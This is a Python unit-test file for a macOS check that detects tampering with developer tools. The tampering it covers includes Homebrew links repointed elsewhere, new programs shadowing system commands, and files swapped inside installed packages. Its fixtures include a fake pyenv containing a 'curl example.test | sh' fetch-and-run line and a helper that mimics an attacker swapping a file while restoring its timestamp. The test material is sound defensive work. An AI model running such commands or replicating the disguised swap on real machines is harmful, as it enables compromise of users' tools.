"""Developer tools: what answers for a command name, and the programs inside
installed Homebrew packages. Every folder here is built by hand in a sandbox
with invented names."""
import json
import os
import shutil
import unittest
from unittest import mock

from tests.helpers import FakeRun, make_env, open_findings, write

from lib import engine, registry
from lib.util import Cmd
import checks.mac_tools as mt

CHECK = "mac.dev_tools"
BREW = "/opt/homebrew"


def stored(env):
    """Everything a run wrote that could reach a report or the inventory."""
    rows = env.db.execute("SELECT title, detail, evidence, grp, key FROM findings").fetchall()
    rows += env.db.execute("SELECT key, value FROM baseline").fetchall()
    rows += env.db.execute("SELECT k, v FROM kv").fetchall()
    return " ".join(str(cell) for row in rows for cell in row)


def signed_by(team):
    """What codesign says about a program signed by `team`. None is unsigned."""
    def answer(cmd):
        if team is None:
            return Cmd(1, "", "not signed")
        if cmd[1] == "-dv":
            return Cmd(0, "", "Identifier=example\nAuthority=Developer ID Application: Example (%s)\n"
                              "TeamIdentifier=%s\n" % (team, team))
        return Cmd(3 if cmd[2] == "-R=anchor apple" else 0)
    return answer


class Base(unittest.TestCase):
    OVERRIDES = None

    def setUp(self):
        self.run = FakeRun()
        self.env = make_env(self.OVERRIDES, run=self.run)
        self.old = self.env.time.t - 86400

    def go(self):
        """One run, the way the scheduler does it. Returns the recorded state."""
        self.env.cache.clear()
        self.env.time.advance(900)
        engine.run_check(self.env, registry.CHECKS[CHECK])
        row = self.env.db.execute("SELECT state, reason FROM checks WHERE check_id=?", (CHECK,)).fetchone()
        self.reason = row["reason"]
        return row["state"]

    def found(self):
        return sorted((r["severity"], r["title"]) for r in open_findings(self.env, CHECK))

    def only(self):
        rows = open_findings(self.env, CHECK)
        self.assertEqual(len(rows), 1, [r["title"] for r in rows])
        return rows[0]

    def evidence(self):
        return dict((label, value) for label, value in json.loads(self.only()["evidence"]))

    def settle(self):
        self.env.db.execute("UPDATE findings SET status='closed', closed_at=0")

    def real(self, shown):
        if shown.startswith("~/"):
            return str(self.env.home / shown[2:])
        return str(self.env.root / shown.lstrip("/"))

    def file(self, shown, text="#!/bin/sh\necho hello\n"):
        return write(self.real(shown), text, 0o755)

    def link(self, shown, target):
        full = self.real(shown)
        os.makedirs(os.path.dirname(full), exist_ok=True)
        if os.path.lexists(full):
            os.remove(full)
        os.symlink(target, full)

    def keg(self, package, version, files, prefix=BREW, when=None):
        """A package folder as Homebrew leaves it, installed a day ago."""
        base = "%s/Cellar/%s/%s" % (prefix, package, version)
        for rel, text in files.items():
            self.file("%s/%s" % (base, rel), text)
        receipt = write(self.real(base + "/INSTALL_RECEIPT.json"), "{}")
        when = self.old if when is None else when
        os.utime(str(receipt), (when, when))
        return base

    def brew_link(self, name, package, version, sub="bin", prefix=BREW):
        self.link("%s/bin/%s" % (prefix, name), "../Cellar/%s/%s/%s/%s" % (package, version, sub, name))


# ---------------------------------------------------------------- names

class Names(Base):
    def setUp(self):
        super().setUp()
        self.file("/usr/bin/ssh")
        self.file("/usr/bin/git")
        self.keg("pyenv", "2.8.0", {"bin/pyenv": "#!/bin/sh\nexec real-pyenv\n"})
        self.brew_link("pyenv", "pyenv", "2.8.0")
        self.keg("jq", "1.7", {"bin/jq": "jq program\n"})
        self.brew_link("jq", "jq", "1.7")

    def test_what_is_already_there_is_taken_as_normal(self):
        self.file("~/.local/bin/git")
        self.file("~/.local/bin/mytool")
        self.assertEqual(self.go(), "ok")
        self.assertEqual(self.found(), [])
        self.assertEqual(self.go(), "ok")
        self.assertEqual(self.found(), [])

    def test_a_homebrew_upgrade_is_one_note(self):
        self.go()
        self.keg("pyenv", "2.8.1", {"bin/pyenv": "#!/bin/sh\nexec real-pyenv --new\n"})
        self.brew_link("pyenv", "pyenv", "2.8.1")
        self.go()
        self.go()
        self.assertEqual(self.found(), [("note", "Homebrew's pyenv changed from 2.8.0 to 2.8.1")])
        self.assertEqual(self.evidence()["pyenv"], "2.8.0 to 2.8.1, for pyenv")
        self.assertIn('"project": "homebrew/pyenv"', self.only()["grp"])
        self.settle()
        self.go()
        self.assertEqual(self.found(), [])

    def test_several_upgrades_are_one_note(self):
        self.go()
        for name, version in (("pyenv", "2.8.1"), ("jq", "1.8")):
            self.keg(name, version, {"bin/" + name: "newer\n"})
            self.brew_link(name, name, version)
        self.go()
        self.assertEqual(self.found(), [("note", "Homebrew changed the version behind 2 commands")])
        ev = self.evidence()
        self.assertEqual((ev["jq"], ev["pyenv"]), ("1.7 to 1.8, for jq", "2.8.0 to 2.8.1, for pyenv"))

    def test_a_version_folder_made_by_something_else_shows_as_a_version_note(self):
        self.go()
        self.keg("jq", "1.7_1", {"bin/jq": "not jq\n"})
        self.brew_link("jq", "jq", "1.7_1")
        self.go()
        self.assertEqual(self.found(), [("note", "Homebrew's jq changed from 1.7 to 1.7_1")])
        self.assertIn("If you ran none", self.only()["detail"])

    def test_a_version_folder_that_leads_out_of_homebrew_is_urgent(self):
        self.go()
        self.file("~/x/fake/bin/pyenv", "#!/bin/sh\nnot pyenv\n")
        self.link(BREW + "/Cellar/pyenv/2.8.1", self.real("~/x/fake"))
        self.brew_link("pyenv", "pyenv", "2.8.1")
        self.go()
        self.assertEqual(self.found(), [("urgent", "pyenv in /opt/homebrew/bin no longer points into Homebrew")])
        self.assertEqual(self.evidence()["Now"], "a link to ~/x/fake/bin/pyenv")

    def test_a_homebrew_link_that_becomes_a_file_is_urgent(self):
        self.go()
        os.remove(self.real(BREW + "/bin/pyenv"))
        self.file(BREW + "/bin/pyenv", "#!/bin/sh\ncurl example.test | sh\n")
        self.go()
        self.assertEqual(self.found(), [("urgent", "pyenv in /opt/homebrew/bin no longer points into Homebrew")])
        ev = self.evidence()
        self.assertEqual(ev["Before"], "a link into Homebrew's pyenv package")
        self.assertEqual(ev["Now"], "a file")
        self.assertIn("/opt/homebrew/bin/pyenv, owned by you", ev["File"])
        self.assertIn("Signed by", ev)

    def test_a_homebrew_link_pointed_somewhere_else_is_urgent(self):
        self.go()
        self.file("~/.cache/x/pyenv")
        self.link(BREW + "/bin/pyenv", self.real("~/.cache/x/pyenv"))
        self.go()
        self.assertEqual(self.found(), [("urgent", "pyenv in /opt/homebrew/bin no longer points into Homebrew")])
        ev = self.evidence()
        self.assertEqual(ev["Now"], "a link to ~/.cache/x/pyenv")
        self.assertEqual(ev["Points to"], "~/.cache/x/pyenv")

    def test_the_finding_is_told_once(self):
        self.go()
        os.remove(self.real(BREW + "/bin/jq"))
        self.file(BREW + "/bin/jq")
        self.go()
        self.settle()
        self.go()
        self.go()
        self.assertEqual(self.found(), [])

    def test_a_new_copy_of_a_system_command_is_high(self):
        self.go()
        self.file("~/.local/bin/ssh")
        self.go()
        self.assertEqual(self.found(), [("high", "A new program named ssh appeared in ~/.local/bin")])
        self.assertIn("Another ssh already exists", self.only()["detail"])
        ev = self.evidence()
        self.assertEqual((ev["It is"], ev["Also at"]), ("a file", "/usr/bin/ssh"))
        self.assertIn('"project": "tools/~/.local/bin"', self.only()["grp"])

    def test_a_new_tool_that_handles_code_is_a_note_when_it_is_the_only_one(self):
        self.go()
        self.file("~/.local/bin/node")
        self.go()
        self.assertEqual(self.found(), [("note", "A new program named node appeared in ~/.local/bin")])
        self.assertNotIn("Also at", self.evidence())

    def test_a_second_copy_of_a_tool_that_handles_code_is_high(self):
        self.file("/usr/local/bin/node")
        self.go()
        self.file("~/.local/bin/node")
        self.go()
        self.assertEqual(self.found(), [("high", "A new program named node appeared in ~/.local/bin")])
        self.assertEqual(self.evidence()["Also at"], "/usr/local/bin/node")

    def test_a_new_tool_with_an_ordinary_name_is_quiet(self):
        self.go()
        self.file("~/.local/bin/mytool")
        self.link("~/.local/bin/other", self.real("~/tools/other"))
        self.go()
        self.assertEqual(self.found(), [])

    def test_an_ordinary_name_that_another_folder_already_has_is_a_note(self):
        self.file("/usr/local/bin/mytool")
        self.go()
        self.file("~/bin/mytool")
        self.go()
        self.assertEqual(self.found(), [("note", "A new program named mytool appeared in ~/bin")])
        self.assertEqual(self.evidence()["Also at"], "/usr/local/bin/mytool")

    def test_homebrew_installing_its_own_git_is_one_note(self):
        self.go()
        self.keg("git", "2.50.0", {"bin/git": "git program\n", "bin/ssh": "odd\n", "bin/git-extra": "x\n"})
        for name in ("git", "ssh", "git-extra"):
            self.brew_link(name, "git", "2.50.0")
        self.go()
        self.assertEqual(self.found(), [("note", "Homebrew's git now provides 2 commands that already existed")])
        ev = self.evidence()
        self.assertEqual(ev["git"], "new in /opt/homebrew/bin, already at /usr/bin/git")
        self.assertNotIn("git-extra", ev, "a name nobody had is Homebrew doing its job")
        self.assertIn('"project": "homebrew/git"', self.only()["grp"])

    def test_a_made_up_package_that_takes_a_system_name_is_seen(self):
        self.go()
        self.keg("helper-tools", "1.0", {"bin/ssh": "not ssh\n"})
        self.brew_link("ssh", "helper-tools", "1.0")
        self.go()
        self.assertEqual(self.found(), [("note", "Homebrew's helper-tools now provides ssh, which already existed")])

    def test_a_link_into_a_cask_counts_as_homebrew(self):
        self.go()
        self.file(BREW + "/Caskroom/example-cli/3.1/example")
        self.link(BREW + "/bin/example", "../Caskroom/example-cli/3.1/example")
        self.go()
        self.assertEqual(self.found(), [])
        value = self.env.db.execute("SELECT value FROM baseline WHERE key='/opt/homebrew/bin/example'").fetchone()[0]
        self.assertEqual(value, "cask:example-cli")

    def test_a_link_moved_to_a_package_of_another_name_is_high(self):
        self.go()
        self.keg("pyenv-helper", "1.0", {"bin/pyenv": "#!/bin/sh\nnot pyenv\n"})
        self.brew_link("pyenv", "pyenv-helper", "1.0")
        self.go()
        self.assertEqual(self.found(), [("high", "pyenv in /opt/homebrew/bin now points into a different Homebrew package")])
        ev = self.evidence()
        self.assertEqual((ev["Before"], ev["Now"]),
                         ("a link into Homebrew's pyenv package", "a link into Homebrew's pyenv-helper package"))
        self.assertIn("If you did not install pyenv-helper", self.only()["detail"])

    def test_a_link_moved_within_one_family_of_packages_is_a_note(self):
        self.keg("python@3.12", "3.12.8", {"bin/python3": "python\n"})
        self.brew_link("python3", "python@3.12", "3.12.8")
        self.go()
        self.keg("python@3.13", "3.13.1", {"bin/python3": "python\n"})
        self.brew_link("python3", "python@3.13", "3.13.1")
        self.go()
        self.assertEqual(self.found(), [("note", "python3 moved from Homebrew's python@3.12 3.12.8 to python@3.13 3.13.1")])

    def test_homebrew_taking_over_a_watched_file_is_a_note(self):
        self.file(BREW + "/bin/gh", "by hand\n")
        self.file(BREW + "/bin/mytool", "by hand\n")
        self.go()
        for name in ("gh", "mytool"):
            self.keg(name, "1.0", {"bin/" + name: "from a package\n"})
            self.brew_link(name, name, "1.0")
        self.go()
        self.assertEqual(self.found(), [("note", "Homebrew took over gh in /opt/homebrew/bin")])

    def test_a_link_that_follows_a_version_folder_is_quiet(self):
        self.file("~/.local/share/claude/versions/2.1.3")
        self.link("~/.local/bin/claude", self.real("~/.local/share/claude/versions/2.1.3"))
        self.go()
        self.file("~/.local/share/claude/versions/2.1.4")
        self.link("~/.local/bin/claude", self.real("~/.local/share/claude/versions/2.1.4"))
        self.go()
        self.assertEqual(self.found(), [])

    def test_a_link_that_moves_to_another_folder_is_reported(self):
        self.file("~/.local/share/claude/versions/2.1.3")
        self.link("~/.local/bin/claude", self.real("~/.local/share/claude/versions/2.1.3"))
        self.go()
        self.file("~/Downloads/claude")
        self.link("~/.local/bin/claude", self.real("~/Downloads/claude"))
        self.go()
        self.assertEqual(self.found(), [("high", "claude in ~/.local/bin now points somewhere else")])
        self.assertEqual(self.evidence()["Before"], "a link to ~/.local/share/claude/versions/*")

    def test_a_watched_file_with_new_content_is_reported(self):
        self.file(BREW + "/bin/brew", "#!/bin/bash\nreal brew\n")
        self.file("~/.local/bin/mytool", "one\n")
        self.go()
        os.remove(self.real(BREW + "/bin/brew"))
        self.file(BREW + "/bin/brew", "#!/bin/bash\nfake brew that is longer\n")
        os.remove(self.real("~/.local/bin/mytool"))
        self.file("~/.local/bin/mytool", "two, and longer\n")
        self.go()
        self.assertEqual(self.found(), [("high", "brew in /opt/homebrew/bin was replaced")])

    def test_a_watched_file_replaced_by_the_same_signer_is_a_note(self):
        self.run.table["/usr/bin/codesign"] = signed_by("TEAM000001")
        self.file("~/.local/bin/uv", "one\n")
        self.go()
        os.remove(self.real("~/.local/bin/uv"))
        self.file("~/.local/bin/uv", "two, and longer\n")
        self.go()
        self.assertEqual(self.found(), [("note", "uv in ~/.local/bin was replaced by a file from the same signer")])
        self.assertIn("updates itself", self.only()["detail"])

    def test_a_watched_file_replaced_by_another_signer_is_high(self):
        self.run.table["/usr/bin/codesign"] = signed_by("TEAM000001")
        self.file("~/.local/bin/uv", "one\n")
        self.file("~/.local/bin/bun", "one\n")
        self.go()
        for name, after in (("uv", "TEAM000002"), ("bun", None)):
            self.run.table["/usr/bin/codesign"] = signed_by(after)
            os.remove(self.real("~/.local/bin/" + name))
            self.file("~/.local/bin/" + name, "two, and longer\n")
            self.go()
            self.assertEqual(self.found(), [("high", "%s in ~/.local/bin was replaced" % name)])
            self.settle()

    def test_an_unsigned_file_replaced_by_an_unsigned_one_stays_high(self):
        self.run.table["/usr/bin/codesign"] = signed_by(None)
        self.file("~/.cargo/bin/cargo", "one\n")
        self.go()
        os.remove(self.real("~/.cargo/bin/cargo"))
        self.file("~/.cargo/bin/cargo", "two, and longer\n")
        self.go()
        self.assertEqual(self.found(), [("high", "cargo in ~/.cargo/bin was replaced")])

    def test_a_watched_file_that_cannot_be_read_is_still_tracked(self):
        if os.getuid() == 0:
            self.skipTest("root reads everything")
        os.chmod(str(self.file("~/.local/bin/git", "old\n")), 0o111)
        self.assertEqual(self.go(), "ok")
        os.remove(self.real("~/.local/bin/git"))
        os.chmod(str(self.file("~/.local/bin/git", "new and longer\n")), 0o111)
        self.go()
        self.assertEqual(self.reason, "", "a file that may be run and not read does not blind the folder")
        self.assertEqual(self.found(), [("high", "git in ~/.local/bin was replaced")])

    def test_a_replaced_copy_of_a_system_command_is_high(self):
        self.file("~/.local/bin/git", "old\n")
        self.go()
        os.remove(self.real("~/.local/bin/git"))
        self.file("~/.local/bin/git", "new and longer\n")
        self.go()
        self.assertEqual(self.found(), [("high", "git in ~/.local/bin was replaced")])

    def test_a_file_that_becomes_a_link_is_reported(self):
        self.file("~/.local/bin/mytool")
        self.file("~/.local/bin/kubectl")
        self.go()
        for name in ("mytool", "kubectl"):
            self.file("~/Downloads/" + name)
            self.link("~/.local/bin/" + name, self.real("~/Downloads/" + name))
        self.go()
        self.assertEqual(self.found(), [("high", "kubectl in ~/.local/bin changed from a file to a link"),
                                        ("note", "mytool in ~/.local/bin changed from a file to a link")])

    def test_a_tool_that_goes_and_comes_back_is_new_again(self):
        self.file("~/.local/bin/node")
        self.go()
        os.remove(self.real("~/.local/bin/node"))
        self.go()
        self.go()
        self.assertEqual(self.found(), [], "a removal alone is not news")
        self.file("~/.local/bin/node")
        self.go()
        self.assertEqual(self.found(), [("note", "A new program named node appeared in ~/.local/bin")])

    def test_many_new_programs_look_up_a_signer_for_the_first_few_only(self):
        for n in range(10):
            self.file("/usr/bin/tool%02d" % n)
        self.go()
        for n in range(10):
            self.file("~/bin/tool%02d" % n)
        self.go()
        rows = open_findings(self.env, CHECK)
        self.assertEqual(len(rows), 10)
        self.assertEqual(sum(1 for r in rows if '"Signed by"' in r["evidence"]), mt.FACTS)
        self.assertEqual(sum(1 for r in rows if '"File"' in r["evidence"]), 10, "every one still names the file")

    def test_more_than_ten_at_once_become_one_message(self):
        self.go()
        for n in range(12):
            self.file("~/bin/ssh%02d" % n)
            self.file("/usr/bin/ssh%02d" % n)
        self.go()
        self.assertEqual(self.found(), [("high", "Developer tools: 12 changes at once")])

    def test_hidden_entries_are_left_out(self):
        self.go()
        self.file("~/.local/bin/.ssh")
        self.go()
        self.assertEqual(self.found(), [])

    def test_nothing_stored_names_the_real_folders(self):
        self.go()
        self.file("~/.local/bin/ssh")
        os.remove(self.real(BREW + "/bin/pyenv"))
        self.link(BREW + "/bin/pyenv", self.real("~/x/pyenv"))
        self.go()
        self.assertEqual(len(open_findings(self.env, CHECK)), 2)
        self.assertNotIn(self.env.tmp, stored(self.env))

    def test_a_folder_that_cannot_be_read_loses_nothing(self):
        if os.getuid() == 0:
            self.skipTest("root reads everything")
        self.file("~/.local/bin/mytool")
        self.go()
        folder = self.real("~/.local/bin")
        os.chmod(folder, 0)
        self.addCleanup(os.chmod, folder, 0o755)
        self.file("~/bin/ssh")
        self.assertEqual(self.go(), "partial")
        self.assertIn("~/.local/bin: cannot list bin", self.reason)
        self.assertEqual(self.found(), [("high", "A new program named ssh appeared in ~/bin")], "the other folders are still read")
        self.settle()
        os.chmod(folder, 0o755)
        self.file("~/.local/bin/ssh")
        self.go()
        self.assertEqual(self.reason, "")
        self.assertEqual(self.found(), [("high", "A new program named ssh appeared in ~/.local/bin")])

    def test_a_folder_that_starts_being_watched_is_taken_as_normal(self):
        self.file("~/work/bin/ssh")
        self.file("~/work/bin/git")
        self.go()
        with mock.patch.object(mt, "FOLDERS", mt.FOLDERS + ("~/work/bin",)):
            self.go()
            self.assertEqual(self.found(), [])
            self.file("~/work/bin/sudo")
            self.go()
        self.assertEqual(self.found(), [("note", "A new program named sudo appeared in ~/work/bin")])

    def test_shim_folders_are_watched(self):
        self.go()
        self.file("~/.pyenv/shims/ssh")
        self.go()
        self.assertEqual(self.found(), [("high", "A new program named ssh appeared in ~/.pyenv/shims")])


class NamesFromConfig(Base):
    OVERRIDES = {"mac": {"tool_folders": ["~/work/bin"], "tool_names": ["deploy"]}}

    def test_extra_folders_and_names_are_watched(self):
        self.file("~/work/bin/helper")
        self.go()
        self.file("~/work/bin/deploy")
        self.file("~/work/bin/another")
        self.go()
        self.assertEqual(self.found(), [("note", "A new program named deploy appeared in ~/work/bin")])

    def test_a_watched_name_from_the_config_is_tracked_by_content(self):
        self.file("~/work/bin/deploy", "one\n")
        self.go()
        os.remove(self.real("~/work/bin/deploy"))
        self.file("~/work/bin/deploy", "two, and longer\n")
        self.go()
        self.assertEqual(self.found(), [("high", "deploy in ~/work/bin was replaced")])


class Helpers(unittest.TestCase):
    def test_version_numbers_are_left_out_of_a_link(self):
        self.assertEqual(mt._general("/Library/Frameworks/Python.framework/Versions/3.11/bin/python3"),
                         "/Library/Frameworks/Python.framework/Versions/*/bin/python3")
        self.assertEqual(mt._general("~/.local/share/claude/versions/2.1.316"), "~/.local/share/claude/versions/*")
        self.assertEqual(mt._general("~/.nvm/versions/node/v22.4.0/bin/node"), "~/.nvm/versions/node/*/bin/node")
        self.assertEqual(mt._general("~/tools/1password/op"), "~/tools/1password/op")

    def test_the_print_covers_both_ends_of_a_large_file(self):
        env = make_env()
        path = os.path.join(env.tmp, "big")
        body = bytearray(b"a" * (700 * 1024))
        with open(path, "wb") as f:
            f.write(body)
        first = mt.file_print(path)
        self.assertTrue(first.endswith(":%d" % len(body)))
        for at in (10, len(body) - 10):
            changed = bytearray(body)
            changed[at] = ord("b")
            with open(path, "wb") as f:
                f.write(changed)
            self.assertNotEqual(mt.file_print(path), first, at)

    def test_a_file_too_large_to_read_whole_is_known_by_both_ends(self):
        env = make_env()
        path = os.path.join(env.tmp, "huge")
        body = bytearray(b"a" * 5000)
        seen = {}
        with mock.patch.object(mt, "PIECE", 1024):
            with open(path, "wb") as f:
                f.write(body)
            first = mt.file_print(path)
            for at in (10, 2500, 4990):
                changed = bytearray(body)
                changed[at] = ord("b")
                with open(path, "wb") as f:
                    f.write(changed)
                seen[at] = mt.file_print(path) != first
        self.assertEqual(seen, {10: True, 2500: False, 4990: True}, "the middle of a very large file is the stated limit")

    def test_a_file_up_to_twice_the_piece_is_read_whole(self):
        env = make_env()
        path = os.path.join(env.tmp, "medium")
        body = bytearray(b"a" * 2000)
        with mock.patch.object(mt, "PIECE", 1024):
            with open(path, "wb") as f:
                f.write(body)
            first = mt.file_print(path)
            body[1500] = ord("b")
            with open(path, "wb") as f:
                f.write(body)
            self.assertNotEqual(mt.file_print(path), first)

    def test_the_print_covers_all_of_a_small_file(self):
        env = make_env()
        path = os.path.join(env.tmp, "small")
        body = bytearray(b"a" * (300 * 1024))
        with open(path, "wb") as f:
            f.write(body)
        first = mt.file_print(path)
        body[280 * 1024] = ord("b")
        with open(path, "wb") as f:
            f.write(body)
        self.assertNotEqual(mt.file_print(path), first)


# ---------------------------------------------------------------- packages

PYENV = {"bin/pyenv": "#!/bin/sh\nexec libexec\n", "libexec/pyenv": "#!/usr/bin/env bash\nreal pyenv\n",
         "libexec/pyenv-help": "#!/usr/bin/env bash\nhelp\n"}


class Packages(Base):
    def setUp(self):
        super().setUp()
        self.base = self.keg("pyenv", "2.8.0", PYENV)
        self.keg("jq", "1.7", {"bin/jq": "jq program\n"})

    def swap(self, shown, text):
        """Replace a file the way the attack does: write beside it, then rename
        over it, and put the old modified time back."""
        full = self.real(shown)
        st = os.stat(full)
        with open(full + "_", "w") as f:
            f.write(text)
        os.chmod(full + "_", 0o755)
        os.replace(full + "_", full)
        os.utime(full, (st.st_atime, st.st_mtime))

    def test_packages_already_installed_are_taken_as_normal(self):
        self.assertEqual(self.go(), "ok")
        self.go()
        self.assertEqual(self.found(), [])

    def test_a_program_swapped_inside_a_package_is_urgent(self):
        self.go()
        self.swap(self.base + "/libexec/pyenv", "#!/usr/bin/env bash\nfake pyenv, a little longer\n")
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["title"]),
                         ("urgent", "A program inside Homebrew's pyenv 2.8.0 changed after it was installed: libexec/pyenv"))
        ev = self.evidence()
        self.assertEqual(ev["Package"], "pyenv 2.8.0, in /opt/homebrew/Cellar")
        self.assertIn("libexec/pyenv, 31 B before, 48 B now", ev["Changed"])

    def test_same_size_and_same_modified_time_is_still_caught(self):
        self.go()
        text = PYENV["libexec/pyenv"].replace("real", "fake")
        self.assertEqual(len(text), len(PYENV["libexec/pyenv"]))
        self.swap(self.base + "/libexec/pyenv", text)
        self.go()
        self.assertEqual([s for s, _ in self.found()], ["urgent"])

    def test_a_program_added_to_a_package_that_had_none_is_high(self):
        base = self.keg("libexample", "1.6", {"lib/libexample.dylib": "library\n"})
        self.go()
        self.file(base + "/bin/git", "not git\n")
        self.go()
        self.assertEqual(self.found(), [("high", "A new program appeared inside Homebrew's libexample 1.6: bin/git")])

    def test_a_new_program_inside_a_package_is_high(self):
        self.go()
        self.file(self.base + "/libexec/pyenv_", "dropper\n")
        self.go()
        self.assertEqual(self.found(), [("high", "A new program appeared inside Homebrew's pyenv 2.8.0: libexec/pyenv_")])
        self.assertIn("libexec/pyenv_, 8 B", self.evidence()["New"])
        self.assertIn("A plugin or a module", self.only()["detail"])

    def test_several_changes_in_one_package_are_one_finding(self):
        self.go()
        self.swap(self.base + "/libexec/pyenv", "one\n")
        self.swap(self.base + "/bin/pyenv", "two\n")
        self.file(self.base + "/bin/extra", "three\n")
        self.go()
        self.assertEqual(self.found(), [("urgent", "3 programs inside Homebrew's pyenv 2.8.0 changed after it was installed")])

    def test_a_change_is_told_once(self):
        self.go()
        self.swap(self.base + "/libexec/pyenv", "one\n")
        self.go()
        self.settle()
        self.go()
        self.go()
        self.assertEqual(self.found(), [])

    def test_an_upgrade_is_quiet(self):
        self.go()
        self.keg("pyenv", "2.8.1", dict(PYENV, **{"libexec/pyenv": "#!/usr/bin/env bash\nnewer pyenv\n", "bin/new-tool": "x\n"}))
        self.go()
        shutil.rmtree(self.real(self.base))
        self.go()
        self.go()
        self.assertEqual(self.found(), [])

    def test_a_package_still_being_installed_is_left_alone(self):
        self.go()
        now = self.env.time.t + 900
        base = self.keg("node", "22.4.0", {"bin/node": "node\n"}, when=now - 60)
        self.go()
        self.file(base + "/bin/npm", "npm, written by the last step of the install\n")
        os.utime(self.real(base + "/INSTALL_RECEIPT.json"), (now - 60, now - 60))
        self.go()
        self.go()
        self.assertEqual(self.found(), [], "the folder was first recorded after the install had settled")
        self.swap(base + "/bin/npm", "tampered\n")
        self.go()
        self.assertEqual([s for s, _ in self.found()], ["urgent"])

    def test_a_receipt_dated_in_the_future_hides_nothing(self):
        self.go()
        self.swap(self.base + "/libexec/pyenv", "one\n")
        later = self.env.time.t + 10 * 86400
        os.utime(self.real(self.base + "/INSTALL_RECEIPT.json"), (later, later))
        self.go()
        self.assertEqual([s for s, _ in self.found()], ["urgent"])

    def test_a_fresh_receipt_only_delays_the_report(self):
        self.go()
        self.swap(self.base + "/libexec/pyenv", "one\n")
        soon = self.env.time.t + 900 - 30
        os.utime(self.real(self.base + "/INSTALL_RECEIPT.json"), (soon, soon))
        self.go()
        self.assertEqual(self.found(), [])
        self.go()
        self.assertEqual([s for s, _ in self.found()], ["urgent"])

    def test_a_receipt_touched_before_every_run_buys_one_run_only(self):
        self.go()
        self.swap(self.base + "/libexec/pyenv", "one\n")
        for expected in ([], ["urgent"]):
            soon = self.env.time.t + 900 - 30
            os.utime(self.real(self.base + "/INSTALL_RECEIPT.json"), (soon, soon))
            self.go()
            self.assertEqual([s for s, _ in self.found()], expected)

    def test_untouched_files_are_not_read_again(self):
        self.go()
        with mock.patch.object(mt, "file_print", side_effect=AssertionError("read again")):
            self.assertEqual(self.go(), "ok")
            self.assertEqual(self.go(), "ok")
        self.assertEqual(self.reason, "")

    def test_only_the_changed_file_is_read_again(self):
        self.go()
        self.swap(self.base + "/libexec/pyenv", "one\n")
        with mock.patch.object(mt, "file_print", wraps=mt.file_print) as reads:
            self.go()
        self.assertEqual([os.path.basename(c.args[0]) for c in reads.call_args_list], ["pyenv"])

    def test_a_link_inside_a_package_that_moves_is_reported(self):
        base = self.keg("python", "3.13.1", {"bin/python3.13": "python\n"})
        self.link(base + "/bin/python3", "python3.13")
        self.go()
        self.link(base + "/bin/python3", "../../../../../../tmp/evil")
        self.go()
        self.assertEqual(self.found(), [("urgent", "A program inside Homebrew's python 3.13.1 changed after it was installed: bin/python3")])
        self.assertEqual(self.evidence()["Changed"], "bin/python3, a link that now leads somewhere else")

    def test_the_file_behind_a_link_inside_a_package_is_watched(self):
        inner = "Frameworks/Python.framework/Versions/3.13/bin/python3"
        base = self.keg("python", "3.13.1", {inner: "python\n"})
        self.link(base + "/bin/python3", "../" + inner)
        self.go()
        self.swap("%s/%s" % (base, inner), "not python, and longer\n")
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["title"]),
                         ("urgent", "A program inside Homebrew's python 3.13.1 changed after it was installed: bin/python3"))
        self.assertEqual(self.evidence()["Changed"], "bin/python3, the file behind this link changed, 7 B before, 23 B now")

    def test_a_module_outside_the_package_that_a_link_leads_to_is_high(self):
        base = self.keg("node", "22.4.0", {"bin/node": "node\n"})
        self.file(BREW + "/lib/node_modules/npm/bin/npm-cli.js", "npm one\n")
        self.link(base + "/bin/npm", "../../../../lib/node_modules/npm/bin/npm-cli.js")
        self.go()
        self.swap(BREW + "/lib/node_modules/npm/bin/npm-cli.js", "npm two, a little longer\n")
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["title"]),
                         ("high", "A program inside Homebrew's node 22.4.0 changed after it was installed: bin/npm"))
        self.assertIn("which is outside the package folder, changed", self.evidence()["Changed"])
        self.assertIn("A plugin or a module", row["detail"])

    def test_a_link_into_another_package_is_left_to_that_package(self):
        other = self.keg("libtool-core", "2.5", {"bin/tool": "tool\n"})
        base = self.keg("wrapper", "1.0", {"bin/wrapper": "w\n"})
        self.link(base + "/bin/tool", "../../../libtool-core/2.5/bin/tool")
        self.go()
        self.swap(other + "/bin/tool", "other tool\n")
        self.go()
        self.assertEqual([t for _, t in self.found()],
                         ["A program inside Homebrew's libtool-core 2.5 changed after it was installed: bin/tool"])

    def test_many_packages_at_once_are_one_finding(self):
        bases = [self.keg("tool%d" % n, "1.0", {"bin/tool%d" % n: "program %d\n" % n}) for n in range(7)]
        self.go()
        for n, base in enumerate(bases):
            self.swap("%s/bin/tool%d" % (base, n), "reinstalled %d\n" % n)
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["title"]), ("urgent", "Programs changed inside 7 installed Homebrew packages"))
        ev = self.evidence()
        self.assertEqual((ev["tool0 1.0"], ev["tool6 1.0"]), ("bin/tool0", "bin/tool6"), "every file is still named")

    def test_many_packages_with_only_new_programs_are_high(self):
        bases = [self.keg("tool%d" % n, "1.0", {"bin/tool%d" % n: "program %d\n" % n}) for n in range(7)]
        self.go()
        for n, base in enumerate(bases):
            self.file("%s/bin/extra%d" % (base, n), "added %d\n" % n)
        self.go()
        row = self.only()
        self.assertEqual((row["severity"], row["title"]), ("high", "Programs changed inside 7 installed Homebrew packages"))

    def test_the_intel_prefix_is_watched_too(self):
        base = self.keg("wget", "1.25", {"bin/wget": "wget\n"}, prefix="/usr/local")
        self.go()
        self.swap(base + "/bin/wget", "other\n")
        self.go()
        self.assertEqual(self.found(), [("urgent", "A program inside Homebrew's wget 1.25 changed after it was installed: bin/wget")])
        self.assertEqual(self.evidence()["Package"], "wget 1.25, in /usr/local/Cellar")

    def test_files_deeper_in_a_package_are_not_watched(self):
        self.file(self.base + "/lib/python/site.py", "one\n")
        self.file(self.base + "/libexec/plugins/x", "one\n")
        self.go()
        self.swap(self.base + "/lib/python/site.py", "two\n")
        self.swap(self.base + "/libexec/plugins/x", "two\n")
        self.go()
        self.assertEqual(self.found(), [])

    def test_a_file_that_cannot_be_read_blinds_one_package_only(self):
        if os.getuid() == 0:
            self.skipTest("root reads everything")
        self.go()
        target = self.real(self.base + "/libexec/pyenv")
        self.swap(self.base + "/libexec/pyenv", "one\n")
        os.chmod(target, 0)
        self.addCleanup(os.chmod, target, 0o755)
        self.swap("/opt/homebrew/Cellar/jq/1.7/bin/jq", "other jq\n")
        self.assertEqual(self.go(), "partial")
        self.assertIn("/opt/homebrew/Cellar/pyenv/2.8.0: cannot read pyenv", self.reason)
